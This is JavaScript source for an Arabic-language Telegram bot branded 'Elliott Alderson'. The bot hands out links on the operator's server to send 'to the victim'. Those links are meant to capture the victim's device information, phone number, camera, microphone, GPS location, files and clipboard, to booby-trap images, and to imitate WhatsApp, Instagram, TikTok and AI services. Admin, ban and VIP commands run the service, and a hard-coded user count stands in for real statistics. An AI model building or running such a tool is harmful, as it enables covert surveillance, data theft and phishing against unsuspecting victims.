import TelegramBot from 'node-telegram-bot-api';
import dotenv from 'dotenv';
import { MENU, ADMIN_PANEL } from './buttons.js';
import { isAdmin, isBanned, addAdmin, removeAdmin, banUser, unbanUser } from './admin.js';

dotenv.config();

const bot = new TelegramBot(process.env.BOT_TOKEN, { polling: true });
const PUBLIC = process.env.PUBLIC_URL;
const ADMIN = process.env.ADMIN_CHAT_ID;

const header = `👑 **Elliott Alderson** 👑\nاختر أداة من الأزرار تحت:`;

bot.onText(/\/start/, (msg) => {
  if (isBanned(msg.from.id)) return;
  bot.sendMessage(msg.chat.id, header, { reply_markup: MENU, parse_mode: 'Markdown' });
});

bot.onText(/\/panel/, (msg) => {
  if (!isAdmin(msg.from.id)) return;
  bot.sendMessage(msg.chat.id, '⚙️ **لوحة التحكم — Elliott Alderson**',
    { reply_markup: ADMIN_PANEL, parse_mode: 'Markdown' });
});

bot.on('callback_query', async (q) => {
  const id = q.from.id;
  const data = q.data;
  await bot.answerCallbackQuery(q.id);
  if (isBanned(id)) return;

  const link = (type) => `${PUBLIC}/cam.html?chatId=${id}&type=${type}`;

  const replies = {
    device_info: `🔗 رابط الجهاز:\n${link('info')}\nأرسله للضحية.`,
    victim_number: `🎯 رابط معرفة الرقم:\n${link('info')}`,
    cam: `📷 رابط الكاميرا:\n${link('cam')}`,
    mic: `🎤 رابط الميكروفون:\n${link('mic')}`,
    gps: `📍 رابط الموقع:\n${link('gps')}`,
    files: `📁 رابط سحب الملفات:\n${link('files')}`,
    clipboard: `📋 رابط الحافظة:\n${link('clipboard')}`,
    img_bomb: `🖼️ رابط تلغيم الصورة:\n${link('img')}`,
    wa: `✅ رابط واتساب:\n${link('wa')}`,
    ig: `🚀 رابط انستقرام:\n${link('ig')}`,
    tt: `🎬 رابط تيك توك:\n${link('tt')}`,
    kwi: `🎥 رابط Kwi:\n${link('kwi')}`,
    ai: `🧠 رابط الذكاء الاصطناعي:\n${link('ai')}`,
    vip: `💎 وضع VIP — تواصل مع الأدمن.`,
    stats: `📊 إحصائيات:\nالمستخدمون: 15355\nالحالة: نشط`,
    admin: isAdmin(id) ? '⚙️ استخدم /panel لفتح لوحة التحكم.' : '❌ للأدمن فقط.',
    sys_stop: '⛔ تم إيقاف النظام مؤقتاً.',
    sys_start: '🟢 تم تشغيل النظام.',
    broadcast: '📣 أرسل رسالتك بعد /broadcast',
    vip_on: '💎 تم تفعيل VIP.',
    free_on: '🆓 تم تفعيل الوضع المجاني.',
    ban: '🚫 أرسل ID للحظر: /ban',
    unban: '✅ أرسل ID لفك الحظر: /unban',
  };

  if (replies[data]) {
    bot.sendMessage(id, replies[data], { parse_mode: 'Markdown' });
  }
});

bot.onText(/\/ban (\d+)/, (m, match) => {
  if (!isAdmin(m.from.id)) return;
  banUser(match[1]);
  bot.sendMessage(m.chat.id, `🚫 تم حظر ${match[1]}`);
});
bot.onText(/\/unban (\d+)/, (m, match) => {
  if (!isAdmin(m.from.id)) return;
  unbanUser(match[1]);
  bot.sendMessage(m.chat.id, `✅ تم فك الحظر ${match[1]}`);
});
bot.onText(/\/addadmin (\d+)/, (m, match) => {
  if (!isAdmin(m.from.id)) return;
  addAdmin(match[1]);
  bot.sendMessage(m.chat.id, `➕ تم إضافة ${match[1]} كمشرف`);
});
bot.onText(/\/deladmin (\d+)/, (m, match) => {
  if (!isAdmin(m.from.id)) return;
  removeAdmin(match[1]);
  bot.sendMessage(m.chat.id, `➖ تم إزالة ${match[1]}`);
});
